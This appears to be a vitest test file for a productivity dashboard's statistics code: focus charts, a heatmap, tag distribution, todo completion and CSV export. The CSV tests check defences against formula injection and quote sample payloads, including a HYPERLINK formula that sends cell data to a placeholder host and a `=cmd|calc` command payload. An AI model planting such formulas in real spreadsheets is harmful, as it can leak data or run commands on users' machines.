import { describe, expect, it } from 'vitest';
import {
  buildCsv,
  buildCsvFileName,
  buildDailyFocus,
  buildFocusHeatmap,
  buildOverviewCards,
  buildTimeDistribution,
  buildTodoCompletion,
  escapeCsvField,
  focusLevel,
  formatFocusDuration,
  percentDelta,
} from '../src';
import { DAY_MS, toLocalDateKey } from '../src/time';

/**
 * 数据看板的聚合测试。
 *
 * 重点和三处：**日期对齐**（补零与网格起点）、**口径**（多标签、
 * 上期为 0、区间内创建）、以及 **CSV 的公式注入**。
 * 这些都是「数字照样显示出来，只是错了」的地方。
 */

/** 把 `2026-09-16` 解析成本地时间的零点 */
function localMidnight(dateKey: string): number {
  const [year, month, day] = dateKey.split('-').map(Number);
  return new Date(year ?? 0, (month ?? 1) - 1, day ?? 1).getTime();
}

/** 固定的「现在」：2026-09-16（周三）中午 */
const NOW = new Date(2026, 8, 16, 12, 0, 0).getTime();

describe('每日专注（柱状图）', () => {
  it('★ 缺席的日子补零（否则柱状图上整根消失）', () => {
    const points = buildDailyFocus([{ dateKey: '2026-09-16', focusSeconds: 3600, doneCount: 1 }], {
      days: 7,
      now: NOW,
    });

    expect(points).toHaveLength(7);
    // 只有今天有数据，其余都是 0 —— 而不是「数组里只有一项」
    expect(points.filter((point) => point.seconds > 0)).toHaveLength(1);
    expect(points[6]?.dateKey).toBe('2026-09-16');
    expect(points[0]?.dateKey).toBe('2026-09-10');
  });

  it('从早到晚连续，日期不跳', () => {
    const points = buildDailyFocus([], { days: 5, now: NOW });

    for (let index = 1; index < points.length; index += 1) {
      const previous = localMidnight(points[index - 1]?.dateKey ?? '');
      const current = localMidnight(points[index]?.dateKey ?? '');
      expect(current - previous).toBe(DAY_MS);
    }
  });

  it('标签只留月-日，小时保留一位小数', () => {
    const points = buildDailyFocus([{ dateKey: '2026-09-16', focusSeconds: 5400, doneCount: 1 }], {
      days: 1,
      now: NOW,
    });

    expect(points[0]?.label).toBe('09-16');
    expect(points[0]?.hours).toBe(1.5);
  });

  it('days 为 1 时只返回今天', () => {
    const points = buildDailyFocus([], { days: 1, now: NOW });
    expect(points).toHaveLength(1);
    expect(points[0]?.dateKey).toBe(toLocalDateKey(NOW));
  });
});

describe('专注热力图', () => {
  it('★ 网格是「周为列、周一为每列首格」', () => {
    const { cells } = buildFocusHeatmap([], { weeks: 3, now: NOW });

    expect(cells).toHaveLength(21);

    // 每列的第一个都必须是周一（getDay() === 1）
    for (let week = 0; week < 3; week += 1) {
      const key = cells[week * 7]?.date ?? '';
      expect(new Date(localMidnight(key)).getDay(), `${key} 应当是周一`).toBe(1);
    }
  });

  it('★ 未来的格子被标出来，且不计入总数与最大值', () => {
    const { cells, totalSeconds, maxSeconds } = buildFocusHeatmap(
      [{ dateKey: '2026-09-16', focusSeconds: 7200, doneCount: 2 }],
      { weeks: 2, now: NOW },
    );

    // 2026-09-16 是周三，因此本周的周四~周日都是「未来」
    const future = cells.filter((cell) => cell.future);
    expect(future.length).toBeGreaterThan(0);
    // 未来的格子即使有数据也不计入（这里它们本来就没有数据，重点是口径）
    expect(totalSeconds).toBe(7200);
    expect(maxSeconds).toBe(7200);
    // 未来的格子等级恒为 0，不能显示成「那天没专注」
    expect(future.every((cell) => cell.level === 0)).toBe(true);
  });

  it('今天不是未来（边界不能错一天）', () => {
    const { cells } = buildFocusHeatmap([], { weeks: 2, now: NOW });
    const today = cells.find((cell) => cell.date === '2026-09-16');

    expect(today).toBeDefined();
    expect(today?.future).toBe(false);
  });

  it('分级用固定阈值（0 / 30min / 1h / 2h）', () => {
    expect(focusLevel(0)).toBe(0);
    expect(focusLevel(1)).toBe(1);
    expect(focusLevel(1799)).toBe(1);
    expect(focusLevel(1800)).toBe(2);
    expect(focusLevel(3599)).toBe(2);
    expect(focusLevel(3600)).toBe(3);
    expect(focusLevel(7200)).toBe(4);
    expect(focusLevel(99999)).toBe(4);
  });
});

describe('时间分布', () => {
  const tags = [
    { id: 't1', name: '开发', color: '#3b82f6' },
    { id: 't2', name: '设计', color: '#ef4444' },
  ];

  it('按标签聚合，按秒数倒序', () => {
    const { slices, totalSeconds } = buildTimeDistribution({
      focusByTodo: [
        { todoId: 'a', seconds: 3600 },
        { todoId: 'b', seconds: 1800 },
      ],
      todoTags: [
        { todoId: 'a', tagId: 't1' },
        { todoId: 'b', tagId: 't2' },
      ],
      tags,
    });

    expect(totalSeconds).toBe(5400);
    expect(slices.map((slice) => slice.label)).toEqual(['开发', '设计']);
    expect(slices[0]?.percent).toBe(67);
  });

  it('★ 一个任务有多个标签时只算第一个（否则占比之和会超过 100%）', () => {
    const { slices, totalSeconds } = buildTimeDistribution({
      focusByTodo: [{ todoId: 'a', seconds: 3600 }],
      todoTags: [
        { todoId: 'a', tagId: 't1' },
        { todoId: 'a', tagId: 't2' },
      ],
      tags,
    });

    expect(totalSeconds).toBe(3600);
    expect(slices).toHaveLength(1);
    expect(slices[0]?.label).toBe('开发');
    expect(slices.reduce((sum, slice) => sum + slice.seconds, 0)).toBe(3600);
  });

  it('自由专注与无标签任务归入「未分类」', () => {
    const { slices } = buildTimeDistribution({
      focusByTodo: [
        { todoId: null, seconds: 600 },
        { todoId: 'b', seconds: 600 },
      ],
      todoTags: [],
      tags,
    });

    expect(slices).toHaveLength(1);
    expect(slices[0]?.label).toBe('未分类');
    expect(slices[0]?.seconds).toBe(1200);
  });

  it('★ 片数过多时合并为「其他」，并如实标注项数', () => {
    const manyTags = Array.from({ length: 12 }, (_, index) => ({
      id: `t${index}`,
      name: `标签${index}`,
      color: null,
    }));

    const { slices, totalSeconds } = buildTimeDistribution({
      focusByTodo: manyTags.map((tag, index) => ({ todoId: tag.id, seconds: (index + 1) * 60 })),
      todoTags: manyTags.map((tag) => ({ todoId: tag.id, tagId: tag.id })),
      tags: manyTags,
      maxSlices: 5,
    });

    expect(slices).toHaveLength(5);
    expect(slices[4]?.label).toContain('其他（8 项）');
    // 合并后总量不变 —— 这是「合并」而不是「丢弃」
    expect(slices.reduce((sum, slice) => sum + slice.seconds, 0)).toBe(totalSeconds);
  });

  it('没有数据时返回空分布，不抛错', () => {
    const { slices, totalSeconds } = buildTimeDistribution({
      focusByTodo: [],
      todoTags: [],
      tags,
    });

    expect(totalSeconds).toBe(0);
    expect(slices).toEqual([]);
  });

  it('秒数为 0 的条目被忽略（它们不该占用一片）', () => {
    const { slices } = buildTimeDistribution({
      focusByTodo: [{ todoId: 'a', seconds: 0 }],
      todoTags: [{ todoId: 'a', tagId: 't1' }],
      tags,
    });

    expect(slices).toEqual([]);
  });
});

describe('待办完成率', () => {
  const FROM = localMidnight('2026-09-01');
  const TO = localMidnight('2026-10-01');

  it('★ 分母只看区间内创建的任务', () => {
    const result = buildTodoCompletion(
      [
        // 区间内创建并完成
        { status: 'done', dueAt: null, completedAt: FROM + 1000, createdAt: FROM + 10 },
        // 区间内创建但未完成
        { status: 'todo', dueAt: null, completedAt: null, createdAt: FROM + 20 },
        // 上个月创建、本月完成 → 不计入
        { status: 'done', dueAt: null, completedAt: FROM + 1000, createdAt: FROM - DAY_MS },
      ],
      { from: FROM, to: TO, now: NOW },
    );

    expect(result.total).toBe(2);
    expect(result.done).toBe(1);
    expect(result.percent).toBe(50);
  });

  it('★ 没有期限就算准时（不能因为没设到期日而记逾期）', () => {
    const result = buildTodoCompletion(
      [{ status: 'done', dueAt: null, completedAt: FROM + 1000, createdAt: FROM + 10 }],
      { from: FROM, to: TO, now: NOW },
    );

    expect(result.onTime).toBe(1);
  });

  it('超过到期时间完成的才算不准时', () => {
    const result = buildTodoCompletion(
      [
        { status: 'done', dueAt: FROM + 500, completedAt: FROM + 400, createdAt: FROM + 10 },
        { status: 'done', dueAt: FROM + 500, completedAt: FROM + 600, createdAt: FROM + 20 },
      ],
      { from: FROM, to: TO, now: NOW },
    );

    expect(result.onTime).toBe(1);
  });

  it('★ 已完成但缺完成时间时不算准时（宁可少算也不给错成绩）', () => {
    const result = buildTodoCompletion(
      [{ status: 'done', dueAt: FROM + 500, completedAt: null, createdAt: FROM + 10 }],
      { from: FROM, to: TO, now: NOW },
    );

    expect(result.onTime).toBe(0);
  });

  it('★ 逾期与进行中是「当前存量」，不受区间限制', () => {
    const result = buildTodoCompletion(
      [
        // 上个月创建的、现在已逾期 → 仍然要算进「已逾期」
        { status: 'todo', dueAt: NOW - DAY_MS, completedAt: null, createdAt: FROM - 30 * DAY_MS },
        // 正在进行的旧任务
        { status: 'doing', dueAt: null, completedAt: null, createdAt: FROM - 30 * DAY_MS },
      ],
      { from: FROM, to: TO, now: NOW },
    );

    // 但它们不在分母里 —— 这两个数字的时间口径不同，是刻意的
    expect(result.total).toBe(0);
    expect(result.overdue).toBe(1);
    expect(result.doing).toBe(1);
  });

  it('区间内没有任何任务时完成率是 0，不是 NaN', () => {
    const result = buildTodoCompletion([], { from: FROM, to: TO, now: NOW });

    expect(result.total).toBe(0);
    expect(result.percent).toBe(0);
  });
});

describe('概览卡片', () => {
  const base = { focusSeconds: 0, todosDone: 0, notesCreated: 0, streakDays: 0 };

  it('格式化时长：不足一小时用分钟', () => {
    expect(formatFocusDuration(0)).toBe('0h');
    expect(formatFocusDuration(1080)).toBe('18m');
    expect(formatFocusDuration(3600)).toBe('1.0h');
    expect(formatFocusDuration(84600)).toBe('23.5h');
  });

  it('★ 上期为 0：本期有值显示「▲ 新增」，都为 0 才隐藏', () => {
    // 不编百分比（无穷大 / +100% 都会误导），但「从无到有」要标注出来
    expect(percentDelta(5, 0)).toEqual({ text: '▲ 新增', direction: 'up' });
    expect(percentDelta(0, 0)).toBeNull();

    const cards = buildOverviewCards({ ...base, todosDone: 5 }, base);
    const todos = cards.find((card) => card.key === 'todos');
    expect(todos?.deltaText).toBe('▲ 新增');
    expect(todos?.direction).toBe('up');
  });

  it('百分比变化带箭头与方向', () => {
    expect(percentDelta(112, 100)).toEqual({ text: '▲ 12%', direction: 'up' });
    expect(percentDelta(94, 100)).toEqual({ text: '▼ 6%', direction: 'down' });
    expect(percentDelta(100, 100)).toEqual({ text: '—', direction: 'flat' });
  });

  it('★ 连续专注用「天数差」而不是百分比', () => {
    const cards = buildOverviewCards({ ...base, streakDays: 5 }, { ...base, streakDays: 3 });
    const streak = cards.find((card) => card.key === 'streak');

    // 从 3 天到 5 天：如果按百分比会是 ▲ 67%，但人不这么理解习惯
    expect(streak?.deltaText).toBe('▲ 2 天');
    expect(streak?.value).toBe('5 天');
  });

  it('四张卡片的顺序与标识固定', () => {
    const cards = buildOverviewCards(base, base);
    expect(cards.map((card) => card.key)).toEqual(['focus', 'todos', 'notes', 'streak']);
  });

  it('连续天数下降时方向为 down', () => {
    const cards = buildOverviewCards({ ...base, streakDays: 1 }, { ...base, streakDays: 4 });
    const streak = cards.find((card) => card.key === 'streak');

    expect(streak?.deltaText).toBe('▼ 3 天');
    expect(streak?.direction).toBe('down');
  });
});

describe('★ CSV 导出', () => {
  it('★ 公式注入被前置单引号挡住', () => {
    /*
     * Excel / Sheets 会把 `=` `+` `-` `@` 开头的单元格当公式求值。
     * 而标题是用户可控的（还可能来自导入），
     * `=HYPERLINK("http://x/"&A1,"点我")` 是真实存在的钓鱼手法。
     */
    expect(escapeCsvField('=1+1')).toBe("'=1+1");
    expect(escapeCsvField('+SUM(A1)')).toBe("'+SUM(A1)");
    expect(escapeCsvField('-2+3')).toBe("'-2+3");
    expect(escapeCsvField('@import')).toBe("'@import");
  });

  it('普通文本不加任何东西', () => {
    expect(escapeCsvField('写周报')).toBe('写周报');
    expect(escapeCsvField('hello world')).toBe('hello world');
  });

  it('含逗号/引号的字段被正确引用与转义', () => {
    // 不加引号会让后面所有列往右串一格
    expect(escapeCsvField('a,b')).toBe('"a,b"');
    expect(escapeCsvField('说"你好"')).toBe('"说""你好"""');
  });

  it('换行被压成空格（保住「一行一条记录」）', () => {
    expect(escapeCsvField('第一行\n第二行')).toBe('第一行 第二行');
  });

  it('★ 带 UTF-8 BOM（否则 Excel 打开是乱码）', () => {
    const csv = buildCsv([['标题', '时长']]);

    expect(csv.startsWith('\uFEFF')).toBe(true);
    expect(csv).toContain('标题,时长');
  });

  it('用 CRLF 结尾（RFC 4180）', () => {
    expect(buildCsv([['a'], ['b']])).toBe('\uFEFFa\r\nb\r\n');
  });

  it('★ 注入防护在整行拼接里同样生效', () => {
    const csv = buildCsv([['=cmd|calc', '普通']]);
    expect(csv).toContain("'=cmd|calc");
  });

  it('文件名带日期后缀', () => {
    expect(buildCsvFileName('workbench-stats', NOW)).toBe('workbench-stats-2026-09-16.csv');
  });
});
